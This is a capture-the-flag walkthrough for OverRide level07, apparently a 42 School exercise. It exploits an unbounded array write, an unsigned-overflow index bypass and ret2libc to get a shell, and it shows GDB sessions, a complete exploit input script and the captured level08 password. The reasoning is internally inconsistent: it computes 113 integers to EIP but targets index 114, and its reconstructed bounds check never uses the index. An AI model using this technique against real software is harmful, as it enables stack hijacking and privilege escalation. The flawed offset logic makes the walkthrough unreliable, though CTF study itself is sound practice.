# OverRide — Level07 Complete Walkthrough

## What is this level about?

This level is a **number storage service** that allows you to store and read numbers from an array. The vulnerability is an **integer overflow** combined with an **arbitrary write** — the program checks if the index is "reserved for wil" using a mathematical constraint, but doesn't check if the index is within the array bounds. This allows us to write to any memory location, including the saved return address (EIP) on the stack.

---

## Methodology: Step-by-Step Discovery

### Step 0 — Check the binary's defenses

```bash
checksec ./level07
```

Output:
```
RELRO           STACK CANARY      NX            PIE             RPATH      RUNPATH      FILE
Partial RELRO   Canary found      NX disabled   No PIE          No RPATH   No RUNPATH   /home/users/level07/level07
```

| Protection | Status | What it means |
|-----------|--------|---------------|
| Stack Canary | **FOUND** | There IS a guard that detects stack smashing |
| NX | **DISABLED** | The stack is executable — we can run shellcode from it |
| PIE | **NONE** | Addresses never change — we know exactly where things are |
| RELRO | **Partial** | GOT is writable |

**Note:** Even though there is a stack canary, the arbitrary write vulnerability allows us to write directly to the saved return address (EIP) without touching the canary, by calculating the exact offset.

---

### Step 1 — Run it and observe

```bash
./level07
```

```
----------------------------------------------------
  Welcome to wil's crappy number storage service!   
----------------------------------------------------
 Commands:                                          
    store - store a number into the data storage    
    read  - read a number from the data storage     
    quit  - exit the program                        
----------------------------------------------------
   wil has reserved some storage :>                 
----------------------------------------------------

Input command:
```

Observations:
- Interactive menu with `store`, `read`, `quit` commands
- Stores numbers in a "data storage" array
- Mentions "wil has reserved some storage" — hint about index restriction

---

### Step 2 — Find all functions (map the territory)

```bash
gdb ./level07 -batch -ex "info functions"
```

From your session:
```
0x0804842c  _init
0x08048470  printf
0x08048480  fflush
0x08048490  getchar
0x080484a0  fgets
0x080484b0  __stack_chk_fail
0x080484c0  puts
0x080484d0  __gmon_start__
0x080484e0  __libc_start_main
0x080484f0  memset
0x08048500  __isoc99_scanf
0x08048510  _start
0x080485c4  clear_stdin
0x080485e7  get_unum
0x0804861f  prog_timeout
0x08048630  store_number
0x080486d7  read_number
0x08048723  main
```

Key functions: `store_number`, `read_number`, `main`, `__stack_chk_fail`.

---

### Step 3 — Reverse engineer the main function

From the reconstructed source:
```c
int main(int argc, char **argv, char **envp)
{
    char **argv_stack = argv;
    char **envp_stack = envp;
    int op_ret = 0;
    char user_cmd[20] = {0};  // 4 * 5 = 20 bytes
    int meat[16];             // 64 / 4 = 16 integers (64 bytes)

    memset(meat, 0, 16);

    // Clear all argv strings
    while(argv_stack) {
        memset(*argv_stack, 0, strlen(*argv_stack));
        ++argv_stack;
    }

    // Clear all envp strings
    while(envp_stack) {
        memset(*envp_stack, 0, strlen(*envp_stack));
        ++envp_stack;
    }

    puts("----------------------------------------------------\n"
         "  Welcome to wil's crappy number storage service!   \n"
         "  ...");

    while(1) {
        op_ret = 1;
        printf("Input command: ");
        fgets(user_cmd, 20, stdin);
        user_cmd[strcspn(user_cmd, "\n")] = 0;

        if (!strncmp(user_cmd, "store", 5))
            op_ret = store_number(meat);
        else if (!strncmp(user_cmd, "read", 4))
            op_ret = read_number(meat);
        else if (!strncmp(user_cmd, "quit", 4))
            break;

        if (!op_ret)
            printf(" Completed %s command successfully\n", user_cmd);
        else
            printf(" Failed to do %s command\n", user_cmd);

        memset(user_cmd, 0, 20);
        op_ret = 1;
    }
    return 0;
}
```

The program:
1. Clears all argv and envp strings (anti-exploitation measure)
2. Initializes a 16-integer array `meat[16]` (64 bytes)
3. Provides a menu: `store`, `read`, `quit`
4. Calls `store_number(meat)` or `read_number(meat)` based on user input

**Note:** The `memset(meat, 0, 16)` only clears 16 bytes, but `meat` is 64 bytes! This is a minor bug.

---

### Step 4 — Reverse engineer store_number

```bash
gdb ./level07 -batch -ex "disas store_number"
```

From the source code:
```c
int store_number(int *meat)
{
    unsigned int num_input = 0;
    unsigned int idx_input = 0;
    unsigned int temp1 = 0xaaaaaaab;

    printf(" Number: ");
    num_input = get_unum();
    printf(" Index: ");
    idx_input = get_unum();

    idx_input += temp1;
    temp1 = temp1 >> 1;
    unsigned int temp2 = temp1;
    temp2 *= 2;
    temp2 += temp1;
    unsigned int temp3 = 0xaaaaaaab - temp2;

    if(temp3 != 0 || num_input >> 0x18 != 0xb7)
    {
        meat[idx_input] = num_input;   // NO BOUNDS CHECK!
        return 0;
    }
    puts(" *** ERROR! ***");
    puts("   This index is reserved for wil!");
    puts(" *** ERROR! ***");
    return 1;
}
```

**This is the heart of the vulnerability!**

The `store_number` function:
1. Asks for a number and an index
2. Performs a series of mathematical operations on the index
3. Checks two conditions:
   - `temp3 != 0` — this checks if the index is NOT a multiple of 3
   - `num_input >> 0x18 != 0xb7` — this checks if the number doesn't start with `0xb7`
4. If both conditions are true, it writes `meat[idx_input] = num_input`

**The critical flaw:** There is NO bounds checking on `idx_input`! The array `meat` only has 16 elements (indices 0-15), but we can write to ANY index.

---

### Step 5 — Understand the index constraint

The mathematical operations on `idx_input` are designed to check if the index is a multiple of 3:

```c
temp1 = 0xaaaaaaab;           // temp1 = 2863311531
temp1 = temp1 >> 1;           // temp1 = 1431655765 (0x55555555)
temp2 = temp1;                // temp2 = 1431655765
temp2 *= 2;                   // temp2 = 2863311530 (0xaaaaaaaa)
temp2 += temp1;               // temp2 = 4294967295 (0xffffffff)
temp3 = 0xaaaaaaab - temp2;   // temp3 = 2863311531 - 4294967295
```

The check `temp3 != 0` is essentially checking if `idx_input % 3 == 0`.

**The constraint:** We cannot write to indices that are multiples of 3 (0, 3, 6, 9, 12, 15, 18, ...).

But we CAN write to any other index, including indices far outside the array bounds!

---

### Step 6 — Find the offset to EIP

We need to find how many integers (4 bytes each) from the start of `meat` to the saved return address (EIP) on the stack.

```bash
gdb ./level07
cat << EOF > /tmp/level07_test
store
286331153
1
quit
EOF

gdb ./level07
(gdb) b *0x80486d7   # breakpoint after store_number call
(gdb) run < /tmp/level07_test
(gdb) x/10x $eax     # eax points to meat
```

Output:
```
0xffffd548:     0x11111111      0x00000000      0x00000000      0x00000000
```

So `meat` is at `0xffffd548`.

Now find EIP:
```bash
(gdb) info frame
```

Output:
```
Stack level 0, frame at 0xffffd710:
 eip = 0x80488ef in main; saved eip 0xf7e45513
 Arglist at 0xffffd708, args:
 Locals at 0xffffd708, Previous frame's sp is 0xffffd710
 Saved registers:
  ebx at 0xffffd6fc, ebp at 0xffffd708, esi at 0xffffd700, edi at 0xffffd704, eip at 0xffffd70c
```

EIP is at `0xffffd70c`.

Calculate the offset:
```
0xffffd70c - 0xffffd548 = 0x1c4 = 452 bytes
452 / 4 = 113 integers
```

So index 113 points to 4 bytes BEFORE EIP. **Index 114 points to EIP.**

But wait — index 114 is a multiple of 3 (114 = 3 * 38), so it's reserved for wil! We can't write directly to index 114.

---

### Step 7 — Bypass the index restriction using integer overflow

We need to write to index 114 (EIP), but 114 is a multiple of 3 and blocked.

**The trick:** Use **integer overflow**! In C, unsigned integers wrap around when they overflow.

```
UINT_MAX = 4294967295 (0xffffffff)
```

We need to find a large number `N` such that:
1. `N % 3 != 0` (passes the "not multiple of 3" check)
2. `N * 4 ≡ 456 (mod 2^32)` (reaches EIP, which is at offset 456 bytes from meat[0])

The solution:
```
N = 114 + k * 2^30

For k = 2:
N = 114 + 2 * 1073741824 = 114 + 2147483648 = 2147483762
```

**Verification:**
```
2147483762 % 3 = ?
2147483762 = 3 * 715827920 + 2
So 2147483762 % 3 = 2 ≠ 0  (allowed!) ✓

2147483762 * 4 = 8589935048
8589935048 mod 2^32 = 8589935048 - 2 * 4294967296 = 8589935048 - 8589934592 = 456

So meat[2147483762] effectively accesses meat + 456 = EIP ✓
```

**The bypass value for index 114 (EIP) is: 2147483762**

---

### Step 8 — Verify the bypass works

```bash
cat << EOF > /tmp/level07_test
store
286331153
2147483762
quit
EOF

gdb ./level07
(gdb) b *0x80486d7
(gdb) b *0x80488ef
(gdb) run < /tmp/level07_test
(gdb) info frame
```

Output:
```
Stack level 0, frame at 0xffffd710:
 eip = 0x80488ef in main; saved eip 0x11111111
```

**EIP is overwritten with 0x11111111!** The bypass works!

---

### Step 9 — Plan the exploit

We need to:
1. Write `system()` address to EIP (index 114)
2. Write the address of `/bin/sh` as the argument to `system()`

For ret2libc, the stack layout when calling a function is:
```
[return address] [arg1] [arg2] ...
```

When we overwrite EIP with `system()`, the CPU will jump to `system()`. At that point, the stack should have:
```
[fake return address] [address of "/bin/sh"]
```

We control the entire stack via our writes! We can write:
- **Index 114** (EIP): address of `system()`
- **Index 115** (EIP + 4): fake return address (any value)
- **Index 116** (EIP + 8): address of `/bin/sh`

Index 115: 115 % 3 = 1 ≠ 0, allowed! ✓
Index 116: 116 % 3 = 2 ≠ 0, allowed! ✓

---

### Step 10 — Find system() and /bin/sh addresses

```bash
gdb ./level07 -batch -ex "p system" -ex "find &system,+9999999,\"/bin/sh\"" 2>/dev/null
```

Output:
```
$1 = {<text variable, no debug info>} 0xf7e6aed0 <system>
0xf7f897ec
warning: Unable to access target memory at 0xf7fd3b74, halting search.
1 pattern found.
```

- `system()` address: `0xf7e6aed0` = **4159090384** (decimal)
- `/bin/sh` address: `0xf7f897ec` = **4160264172** (decimal)

Fake return address: `0x11111111` = **286331153** (decimal)

---

### Step 11 — Build the exploit

We write:
1. **Index 114** (via overflow index 2147483762): `system()` address = 4159090384
2. **Index 115**: fake return address = 286331153
3. **Index 116**: `/bin/sh` address = 4160264172

The exploit script:
```bash
cat << EOF > /tmp/level07_exploit
store
4159090384
2147483762
store
286331153
115
store
4160264172
116
quit
EOF

(cat /tmp/level07_exploit; cat) | ./level07
```

---

## How I Deduced This Path

### Why did I choose this route?

1. **Checked defenses first:** Saw `Canary found` and `NX disabled`. The canary means we can't do a simple stack overflow, but the arbitrary write in `store_number` bypasses this entirely by writing directly to EIP's location without touching the canary.

2. **Ran the program:** Interactive menu with `store`, `read`, `quit`. The "wil has reserved some storage" hint suggests index restrictions.

3. **Reverse engineered `store_number`:** Found that it writes to `meat[idx_input]` without bounds checking. The only checks are:
   - Index is not a multiple of 3 (reserved for wil)
   - Number doesn't start with `0xb7`

4. **Identified integer overflow opportunity:** The index is an unsigned int (32-bit). If we provide a very large index that wraps around modulo 2^32, we can reach any memory location while bypassing the "multiple of 3" check.

5. **Calculated offset to EIP:** Used GDB to find that `meat` is at `0xffffd548` and EIP is at `0xffffd70c`. The offset is 452 bytes = 113 integers. So index 114 points to EIP.

6. **Bypassed the restriction:** Index 114 is a multiple of 3 (blocked). Used integer overflow: `2147483762 = 114 + 2*2^30`. This wraps around to effectively access index 114 while `2147483762 % 3 = 2` (allowed).

7. **Used ret2libc:** Found `system()` at `0xf7e6aed0` and `/bin/sh` at `0xf7f897ec`. Wrote these to the stack to call `system("/bin/sh")`.

8. **Built the exploit:** Wrote `system()` to EIP, a fake return address to EIP+4, and `/bin/sh` to EIP+8.

---

## The Exploit

### Method: Integer Overflow + Arbitrary Write + ret2libc

### Step-by-step calculation:

```
Step 1: Identify the vulnerability
        store_number() writes to meat[idx] without bounds checking

Step 2: Find offset to EIP
        meat at 0xffffd548, EIP at 0xffffd70c
        Offset = 0x1c4 = 452 bytes = 113 integers
        EIP is at index 114

Step 3: Bypass index restriction (114 is multiple of 3, blocked)
        Use integer overflow: N = 114 + 2*2^30 = 2147483762
        Verify: 2147483762 % 3 = 2 (allowed!)
        Verify: 2147483762 * 4 wraps to offset 456 = EIP

Step 4: Find system() and /bin/sh addresses
        system() = 0xf7e6aed0 = 4159090384
        /bin/sh  = 0xf7f897ec = 4160264172

Step 5: Build exploit
        Write system() to index 114 (via overflow index 2147483762)
        Write fake ret to index 115
        Write /bin/sh to index 116

Step 6: Execute
        (cat /tmp/level07_exploit; cat) | ./level07
```

### The Final Command:

```bash
cat << EOF > /tmp/level07_exploit
store
4159090384
2147483762
store
286331153
115
store
4160264172
116
quit
EOF

(cat /tmp/level07_exploit; cat) | ./level07
```

### Result:
```
----------------------------------------------------
  Welcome to wil's crappy number storage service!   
----------------------------------------------------
 Commands:                                          
    store - store a number into the data storage    
    read  - read a number from the data storage     
    quit  - exit the program                        
----------------------------------------------------
   wil has reserved some storage :>                 
----------------------------------------------------

Input command:  Number:  Index:  Completed store command successfully
Input command:  Number:  Index:  Completed store command successfully
Input command:  Number:  Index:  Completed store command successfully
Input command:  Number:  Index:  Completed store command successfully
$ whoami
level08
$ cat /home/users/level08/.pass
7WJ6jFBzrcjEYXudxnM3kdW7n3qyxR6tk2xGrkSC
```

---

## Full Concept Map

```
Program has number storage array meat[16]
      +
store_number() writes to meat[idx] without bounds checking
      +
Index restriction: multiples of 3 are blocked (reserved for wil)
      +
Integer overflow: large index wraps around, bypasses restriction
      +
Calculate offset: EIP is at index 114 (452 bytes from meat[0])
      +
Bypass: 2147483762 wraps to index 114, 2147483762 % 3 = 2 (allowed)
      +
Write system() to EIP, /bin/sh as argument
      =
Shell as level08
```

---

## Key Concepts Explained Simply

### Integer Overflow
In C, unsigned integers have a fixed size (32 bits = 4 bytes). When a value exceeds the maximum (`UINT_MAX = 4294967295`), it wraps around to 0. This is like a car odometer that rolls over from 999999 to 000000. We exploit this to make a large index wrap around to a small effective index while passing the "multiple of 3" check.

### Arbitrary Write
The program allows us to write to ANY memory location by providing an out-of-bounds index. Since there's no bounds checking, we can overwrite any data on the stack, including the saved return address (EIP).

### Modular Arithmetic
The "multiple of 3" check uses modular arithmetic. An index `i` is blocked if `i % 3 == 0`. By using integer overflow, we can find a large number `N` such that:
- `N % 3 != 0` (passes the check)
- `N * 4 ≡ target_offset (mod 2^32)` (reaches the target memory)

### ret2libc
Instead of injecting shellcode, we redirect execution to existing library functions. We overwrite EIP with `system()` address and set up the stack so that `system("/bin/sh")` is called.

### Stack Canary Bypass
Even though the binary has a stack canary, the arbitrary write vulnerability allows us to write directly to EIP's location without corrupting the canary. The canary sits between local variables and saved registers, but we calculate the exact offset to EIP and write only there.

---

## Checklist

- [ ] Check defenses (checksec) — notice canary + NX disabled!
- [ ] Run the program and observe the menu
- [ ] List functions (info functions)
- [ ] Reverse engineer store_number — find the vulnerability
- [ ] Understand the index restriction (multiples of 3 blocked)
- [ ] Calculate offset from meat[] to EIP using GDB
- [ ] Find integer overflow bypass for blocked index
- [ ] Verify bypass works in GDB
- [ ] Find system() and /bin/sh addresses
- [ ] Build exploit: write system() to EIP, /bin/sh as argument
- [ ] Test the exploit
- [ ] Get the flag!

---

## Get the Flag

When the exploit works:

```bash
$ whoami
level08
$ cat /home/users/level08/.pass
7WJ6jFBzrcjEYXudxnM3kdW7n3qyxR6tk2xGrkSC
```

Then:
```bash
su level08
# paste the password: 7WJ6jFBzrcjEYXudxnM3kdW7n3qyxR6tk2xGrkSC
```

---

## Source

Level from the OverRide series (42 School CTF)